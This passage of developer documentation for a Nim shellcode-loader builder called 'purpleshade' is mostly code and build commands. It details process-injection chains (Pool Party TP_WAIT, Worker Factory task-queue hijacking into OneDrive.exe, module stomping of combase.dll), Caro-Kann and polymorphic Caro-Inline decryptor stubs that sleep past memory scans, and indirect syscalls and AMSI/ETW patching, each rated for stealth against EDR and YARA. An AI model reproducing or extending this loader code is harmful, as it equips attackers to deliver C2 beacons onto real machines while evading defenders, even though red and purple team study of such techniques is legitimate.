    let encrypted = xorEncrypt(shellcode, xorKey)

    # Step B: Build 128-byte decryptor stub (x64 assembly)
    # Stub does: Sleep(10s) → XOR decrypt in-place → Execute → Infinite loop
    let stub = buildPoolPartyCaroKannStub(encrypted, xorKey, 10000)

    # Step C: Allocate RW memory in remote process
    let remoteAddr = VirtualAllocEx(hProcess, NULL, stub.len, MEM_COMMIT, PAGE_READWRITE)

    # Step D: Patch stub with runtime addresses (EGG patching)
    # EGG1: Sleep address, EGG2: encrypted shellcode addr, EGG3: decrypted addr
    patchStubEggs(stub, remoteAddr, encrypted)

    # Step E: Write patched stub + encrypted shellcode
    WriteProcessMemory(hProcess, remoteAddr, stub, stub.len)

    # Step F: Change to RWX (decrypt happens in-place)
    VirtualProtectEx(hProcess, remoteAddr, stub.len, PAGE_EXECUTE_READWRITE)

    # Step G: Hijack IoCompletion handle
    let hIoPort = hijackProcessIoPort(hProcess)

    # Step H: Create TP_WAIT object and associate with IoCompletion
    # Callback points to Caro-Kann stub (not shellcode!)
    NtAssociateWaitCompletionPacket(hTpWait, hIoPort, remoteAddr, ...)

    # Step I: Trigger callback - stub executes in target process
```

**Result:**
- ✅ No NtCreateThreadEx (uses TP_WAIT callbacks)
- ✅ Shellcode encrypted during scan (RW memory with random data)
- ✅ 10-second delay before decryption (kernel scan passes)
- ✅ Indirect syscalls including undocumented NtAssociateWaitCompletionPacket
- ✅ IoCompletion handle hijacking (stealthy thread pool abuse)

**Stealth: 10/10**

### Real Example: Worker Factory + Caro-Kann + RWX Hunter

**Command:**
```bash
./purpleshade_builder.exe build -i beacon.bin -o payload.exe \
  --worker-factory --caro-kann --rwx-hunt --indirect-syscalls --inject-process OneDrive.exe
```

**What happens in loader/execution.nim:**

```nim
proc executePayload() =
  # 1. Initialize syscalls (orthogonal)
  when USE_INDIRECT_SYSCALLS:
    initIndirectSyscalls()
    # Result: All syscalls including ReadProcessMemory for TP_POOL reading

  # 2. Decode shellcode
  let shellcode = decodeShellcode()

  # 3. Check combination (hierarchical)
  when USE_WORKER_FACTORY and USE_CARO_KANN and USE_RWX_HUNT:
    echo "[*] Worker Factory + Caro-Kann + RWX Hunter mode (9.5/10 stealth)"

    # Step A: Hunt for existing RWX memory in OneDrive.exe
    let (hProcess, rwxAddr, rwxSize) = findProcessWithRWX("OneDrive.exe")
    # Scans ALL OneDrive.exe processes, picks one with existing RWX region

    # Step B: XOR encrypt shellcode with random key
    let xorKey = generateRandomKey()
    let encrypted = xorEncrypt(shellcode, xorKey)

    # Step C: Write encrypted shellcode to existing RWX region
    # No VirtualAllocEx! Uses memory already in target process
    WriteProcessMemory(hProcess, rwxAddr, encrypted, encrypted.len)

    # Step D: Build Caro-Kann decryptor stub (small, ~128 bytes)
    # Stub does: Sleep(10s) → XOR decrypt at rwxAddr → Execute
    let stub = buildCaroKannStub(rwxAddr, xorKey, encrypted.len, 10000)

    # Step E: Write stub to RWX region (after encrypted shellcode)
    let stubAddr = cast[PVOID](cast[uint](rwxAddr) + encrypted.len)
    WriteProcessMemory(hProcess, stubAddr, stub, stub.len)

    # Step F: Find WorkerFactory handle in target process
    let hWorkerFactory = findWorkerFactoryHandle(hProcess)

    # Step G: Read TP_POOL structure from target process
    let pFullTpPoolBuffer = allocHeap(sizeof(FULL_TP_POOL))
    ReadProcessMemory(hProcess, workerFactoryInfo.StartParameter,
                     pFullTpPoolBuffer, sizeof(FULL_TP_POOL))

    # Step H: Create FULL_TP_WORK structure pointing to Caro-Kann stub
    let pFullTpWork = cast[PFULL_TP_WORK](CreateThreadpoolWork(
      cast[PTP_WORK_CALLBACK](stubAddr),  # Points to stub, not shellcode!
      nil,
      nil
    ))

    # Step I: Associate with target's TP_POOL
    let taskQueue = addr(pFullTpPoolBuffer.TaskQueue[TP_CALLBACK_PRIORITY_HIGH].Queue)
    pFullTpWork.CleanupGroupMember.Pool = cast[PFULL_TP_POOL](workerFactoryInfo.StartParameter)
    pFullTpWork.Task.ListEntry.Flink = taskQueue
    pFullTpWork.Task.ListEntry.Blink = taskQueue
    pFullTpWork.WorkState.Union_1.Exchange = 2

    # Step J: Write FULL_TP_WORK structure to remote process
    let pRemoteFullTpWork = VirtualAllocEx(hProcess, nil, sizeof(FULL_TP_WORK),
                                          MEM_COMMIT, PAGE_READWRITE)
    WriteProcessMemory(hProcess, pRemoteFullTpWork, pFullTpWork, sizeof(FULL_TP_WORK))

    # Step K: Manipulate task queue Flink/Blink to insert work item
    let pRemoteTaskNode = addr(pRemoteFullTpWork.Task.ListEntry)
    WriteProcessMemory(hProcess, addr(taskQueue.Flink), addr pRemoteTaskNode)
    WriteProcessMemory(hProcess, addr(taskQueue.Blink), addr pRemoteTaskNode)

    # Step L: Thread pool worker picks up task, executes Caro-Kann stub
    # Stub sleeps 10s (scan passes), decrypts shellcode, executes beacon
```

**Result:**
- ✅ No new RWX allocation (uses existing RWX in OneDrive.exe)
- ✅ No NtCreateThreadEx (uses thread pool work queue)
- ✅ Shellcode encrypted during scan (RWX contains random XOR'd data)
- ✅ 10-second delay before decryption (kernel memory scan passes)
- ✅ Indirect syscalls including ReadProcessMemory for TP_POOL
- ✅ Work queue manipulation (legitimate thread pool mechanism)
- ✅ Process survives (beacons work perfectly, same CoE limitation as TP_WAIT)

**Stealth: 9.5/10** (ULTIMATE COMBO)

---

### Real Example: Caro-Inline Polymorphic Stub (17 Technique Combos)

**What is Caro-Inline?**

Caro-Inline is an **experimental** runtime polymorphic variant of Caro-Kann two-stage memory scan evasion.

**Key Differences from Static Caro-Kann:**

| Feature | Caro-Kann (Static) | Caro-Inline (Polymorphic) |
|---------|-------------------|---------------------------|
| Stub Source | decryptprotect.bin (1536 bytes, pre-compiled) | Runtime generated (176-244 bytes) |
| Signature | Fixed (same every execution) | Unique (changes every execution) |
| Encryption | Single-byte XOR | DWORD-aligned XOR32 |
| Module Stomping | ❌ Not compatible | ✅ Compatible |
| Technique Coverage | 9 combinations | 17 combinations |
| Detection Evasion | YARA detectable after analysis | Defeats static YARA rules |
| Binary Size | Larger (embeds 1536-byte stub) | Smaller (generates at runtime) |
| Testing Status | ✅ Stable, proven | ⚠️ Experimental, not fully tested |

**Command Example:**
```bash
./purpleshade_builder.exe build -i loader.bin -o payload.exe \
  --caro-inline --module-stomping --enum-monitors --indirect-syscalls
```

**What happens in loader/execution.nim:**

```nim
proc executePayload() =
  # 1. Initialize syscalls (orthogonal)
  when USE_INDIRECT_SYSCALLS:
    initIndirectSyscalls()

  # 2. Decode shellcode
  let shellcode = decodeShellcode()

  # 3. Check combination (hierarchical - TRIPLE COMBO)
  when USE_MODULE_STOMPING and USE_CARO_INLINE and USE_ENUM_MONITORS:
    echo "[*] Module Stomping + Caro-Inline + EnumDisplayMonitors (ULTIMATE)"

    # Step A: Generate random XOR key
    var xorKey: uint32 = cast[uint32](rand(high(int)))

    # Step B: Setup Caro-Inline (polymorphic)
    let (stubAddr, stubSize) = setupCaroKannXor2(shellcode, xorKey, 10000)
    # Returns:
    # - stubAddr: Pointer to RX memory with polymorphic decryptor stub
    # - stubSize: Size of stub (176-244 bytes, varies per execution)
    # Internally:
    # - XOR32 encrypts shellcode with random DWORD-aligned key
    # - Allocates RW memory, writes encrypted shellcode
    # - Generates polymorphic stub: NOP sled + garbage + stack frame + sleep + decrypt + protect + jump
    # - Allocates RX memory, writes stub
    # - Returns (stubAddr, stubSize) to caller

    # Step C: Map combase.dll into memory
    let dllBase = moduleStompCaroInline(stubAddr, "combase.dll")
    # - Loads combase.dll with NtMapViewOfSection
    # - Finds DllGetClassObject export
    # - Stomps export with polymorphic stub bytes
    # - Changes export protection to RX

    # Step D: Execute via callback
    # Cast stub to MONITORENUMPROC callback type
    EnumDisplayMonitors(NULL, NULL, dllExportAddr, 0)
    # - Windows calls DLL export for each monitor
    # - Export points to polymorphic stub
    # - Stub executes: Sleep 10s → XOR32 decrypt → RW→RX → Jump to shellcode
    # - Shellcode runs from combase.dll memory space
```

**Result:**
- ✅ Memory attribution: combase.dll (legitimate Microsoft DLL)
- ✅ Threadless execution: Callback-based (no CreateThread)
- ✅ Runtime polymorphism: Unique stub every execution (defeats YARA)
- ✅ Encrypted during scan: RW memory with random XOR'd data (scan passes)
- ✅ 10-second delay before decryption (kernel memory scan window missed)
- ✅ Indirect syscalls: No EDR hooks (NtMapViewOfSection, NtAllocateVirtualMemory, NtProtectVirtualMemory)

**Stealth: 12/10** (ULTIMATE PURPLE TEAM COMBO)

---

**Caro-Inline Integration Pattern (for future modules):**

When adding a new injection technique, follow this pattern to support Caro-Inline:

```nim
# In your injection technique module (e.g., injection/my_technique.nim)

when USE_MY_TECHNIQUE:
  # Check for Caro-Inline combination
  when USE_CARO_INLINE:
    # Caro-Inline variant
    proc myTechniqueCaroInline(shellcode: seq[byte]): bool =
      # 1. Generate random XOR key
      var xorKey: uint32 = cast[uint32](rand(high(int)))

      # 2. Setup Caro-Inline (returns stub address)
      let (stubAddr, stubSize) = setupCaroKannXor2(shellcode, xorKey, CARO_SLEEP_MS)
      if stubAddr == nil:
        when defined(VERBOSE):
          echo "[!] Caro-Inline setup failed"
        return false

      # 3. YOUR TECHNIQUE: Use stubAddr instead of shellcode address
      # Example for remote injection:
      var hThread: HANDLE
      discard NtCreateThreadEx(
        addr hThread,
        0x1FFFFF,
        nil,
        hProcess,
        stubAddr,  # ← Point to decryptor stub, NOT shellcode!
        nil,
        0, 0, 0, 0,
        nil
      )

      when defined(VERBOSE):
        echo "[+] My Technique + Caro-Inline complete"
        echo &"[*] Stub at: {cast[ByteAddress](stubAddr):#x}"
        echo &"[*] Memory layout: RW encrypted shellcode + RX polymorphic stub"

      return true

  # Plain variant (no Caro-Inline)
  proc myTechniquePlain(shellcode: seq[byte]): bool =
    # Standard implementation without Caro-Inline
    # ...
```

**In loader/execution.nim:**

```nim
# Add combination check (hierarchical - most complex first)
when USE_MY_TECHNIQUE and USE_CARO_INLINE:
  # DUAL COMBO: My Technique + Caro-Inline
  if not myTechniqueCaroInline(shellcode):
    quit(1)
elif USE_MY_TECHNIQUE:
  # SINGLE: My Technique only
  if not myTechniquePlain(shellcode):
    quit(1)
```

**Syscall Requirements for Caro-Inline:**

All Caro-Inline integrations require these syscalls (if syscall mode enabled):

```nim
when USE_CARO_INLINE:
  when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
    # Core Caro-Inline syscalls (always needed)
    resolveSyscall("NtAllocateVirtualMemory")  # Allocate RW for encrypted shellcode
    resolveSyscall("NtAllocateVirtualMemory")  # Allocate RX for stub (separate call)
    resolveSyscall("NtProtectVirtualMemory")   # Change encrypted shellcode RW → RX after decrypt

    # Additional syscalls depend on technique:
    when USE_MY_TECHNIQUE:
      # Add technique-specific syscalls here
      resolveSyscall("NtCreateThreadEx")  # If creating remote thread
      resolveSyscall("NtOpenProcess")     # If remote injection
      # etc.
```

**Testing Checklist for Caro-Inline Integration:**

When adding Caro-Inline support to a new technique:

- [ ] Test with small payload (calc.bin)
- [ ] Test with large payload (loader.bin - 757KB beacon)
- [ ] Test with `--indirect-syscalls`
- [ ] Test with `--direct-syscalls`
- [ ] Test with WinAPI fallback (no syscall flags)
- [ ] Test with `--debug` flag - verify console output shows:
  - `[*] Using Caro-Kann Inline (polymorphic)`
  - `[+] XOR32 encrypted X bytes with key 0x...`
  - `[+] Allocated RW memory at 0x...`
  - `[+] Generated polymorphic Caro-Kann stub: X bytes`
  - `[+] Allocated RX memory at 0x...`
- [ ] Verify memory layout (no RWX regions):
  - Process Explorer: Check memory regions
  - Should see: RW region (encrypted shellcode) + RX region (stub)
  - Should NOT see: RWX regions
- [ ] Verify payload survives 10-second sleep (memory scan window)
- [ ] Check binary size increase (~10-20KB for Caro-Inline runtime generation code)

**Common Pitfalls:**

1. **Pointing thread to shellcode instead of stub**
   ```nim
   # WRONG:
   NtCreateThreadEx(..., shellcodeAddr, ...)  # ❌ Skips decryption!

   # CORRECT:
   NtCreateThreadEx(..., stubAddr, ...)  # ✅ Stub decrypts then executes
   ```

2. **Not checking setupCaroKannXor2() return value**
   ```nim
   # WRONG:
   let (stubAddr, _) = setupCaroKannXor2(...)
   NtCreateThreadEx(..., stubAddr, ...)  # ❌ Crash if stubAddr == nil

   # CORRECT:
   let (stubAddr, _) = setupCaroKannXor2(...)
   if stubAddr == nil:
     return false  # ✅ Handle failure
   ```

3. **Forgetting to initialize syscalls**
   ```nim
   # WRONG (loader/execution.nim):
   when USE_CARO_INLINE:
     let (stubAddr, _) = setupCaroKannXor2(...)  # ❌ Syscalls not initialized!

   # CORRECT:
   when USE_INDIRECT_SYSCALLS:
     initIndirectSyscalls()  # ✅ Initialize FIRST

   when USE_CARO_INLINE:
     let (stubAddr, _) = setupCaroKannXor2(...)  # Now syscalls work
   ```

**All 17 Caro-Inline Combinations:**

For complete documentation of all 17 working Caro-Inline technique combinations with detailed flows, API/syscall lists, and command examples, see:

📄 **[CARO_INLINE_TECHNIQUES.md](CARO_INLINE_TECHNIQUES.md)**

### Where Combinations Live

All combination logic is in **`loader/execution.nim`** (~2,643 lines):

```
loader/execution.nim
├── Initialization (lines 1-500)
│   ├── Guardrails check
│   ├── AMSI/ETW patching
│   └── Syscall initialization
│
├── Mode Detection (lines 500-1000)
│   ├── Local execution
│   ├── Remote (spawn-process)
│   └── Remote (inject-process)
│
└── Technique Combinations (lines 1000-2643)  ← ALL COMBO LOGIC HERE
    ├── Fibers combinations (lines 1950-2050)
    │   ├── Fibers + Stomping + Caro-Kann
    │   ├── Fibers + Stomping
    │   ├── Fibers + Caro-Kann
    │   └── Fibers plain
    │
    ├── Pool Party combinations (lines 1482-1650)
    │   ├── Pool Party + Caro-Kann
    │   └── Pool Party plain
    │
    ├── Worker Factory combinations (lines vary)
    │   ├── Worker Factory + Caro-Kann + RWX Hunter (ULTIMATE 9.5/10)
    │   ├── Worker Factory + Caro-Kann
    │   ├── Worker Factory + RWX Hunter
    │   └── Worker Factory plain
    │
    ├── Threadless combinations (lines 1345-1750)
    │   ├── Threadless + Stomping + Caro-Kann
    │   ├── Threadless + Stomping
    │   ├── Threadless + Caro-Kann
    │   └── Threadless plain
    │
    ├── WTH combinations
    ├── Process Hollowing combinations
    ├── Module Stomping combinations
    └── Plain execution
```

### Adding New Combinations

**Example: Adding PPID Spoofing (orthogonal)**

```nim
# In loader/execution.nim

proc executePayload() =
  # PPID spoofing is orthogonal - apply FIRST
  when USE_PPID_SPOOFING:
    spoofPPID(PPID_TARGET)  # Before spawning process

  # Continue with normal flow
  when USE_FIBERS:
    when USE_MODULE_STOMPING and USE_CARO_KANN:
      fibersModuleStompCaroKann()
    # ... etc
```

**Example: Adding to hierarchy (creates new combo)**

```nim
# Before
when USE_MODULE_STOMPING and USE_CARO_KANN:
  moduleStompCaroKann()

# After (add PPID to combo)
when USE_MODULE_STOMPING and USE_CARO_KANN and USE_PPID_SPOOFING:
  # QUAD COMBO!
  ppidModuleStompCaroKann()
elif USE_MODULE_STOMPING and USE_CARO_KANN:
  # TRIPLE COMBO
  moduleStompCaroKann()
```

### Combination Decision Tree

```
Is my feature a...

INJECTION TECHNIQUE? (Fibers, Hollowing, Stomping, WTH)
├─ Add hierarchical checks in loader/execution.nim
├─ Support Caro-Kann combination
└─ Test with syscalls

EVASION METHOD? (AMSI, ETW, Unhook, Anti-Debug)
├─ Apply early (before injection)
├─ Orthogonal - works with everything
└─ Add to initialization section

ENCRYPTION? (AES, RC4, XOR, Word)
├─ Mutually exclusive with other encryption
├─ Use elif blocks
└─ Decode before injection

SYSCALL METHOD? (Direct, Indirect, Exception Dispatcher)
├─ Orthogonal - works with all injection
├─ Initialize first
└─ Mutually exclusive with other syscall methods
```

## Summary

### Key Takeaways

1. **Modular Development:** Edit small, focused files (200-700 lines)
2. **Single-File Distribution:** Builder embeds 9,564-line file for self-replication
3. **Include Directive:** Nim's textual substitution maintains compatibility
4. **Conditional Compilation:** All features optional via `when defined()`
5. **Dependency Ordering:** Include statements must respect dependencies
6. **Two-Way Architecture:** Best of both worlds (clean code + self-replication)

### Workflow Summary

```bash
# 1. Edit modules
vim injection/poolparty.nim

# 2. Regenerate single file
python generate_single.py

# 3. Compile builder
nim c -d:release purpleshade.nim

# 4. Build payload
./purpleshade_builder.exe build -i beacon.bin -o payload.exe --pool-party-wait --caro-kann
```

### Benefits

✅ **Maintainable:** Small files easy to navigate
✅ **Modular:** Clean separation of concerns
✅ **Self-Replicating:** Builder embeds entire source
✅ **Conditional:** Only compile what's needed
✅ **Compatible:** Works exactly like old single-file version
✅ **Extensible:** New techniques (Pool Party, RWX Hunt) integrate seamlessly

---

**For module development guide, see:** [MODULE_GUIDE.md](MODULE_GUIDE.md)
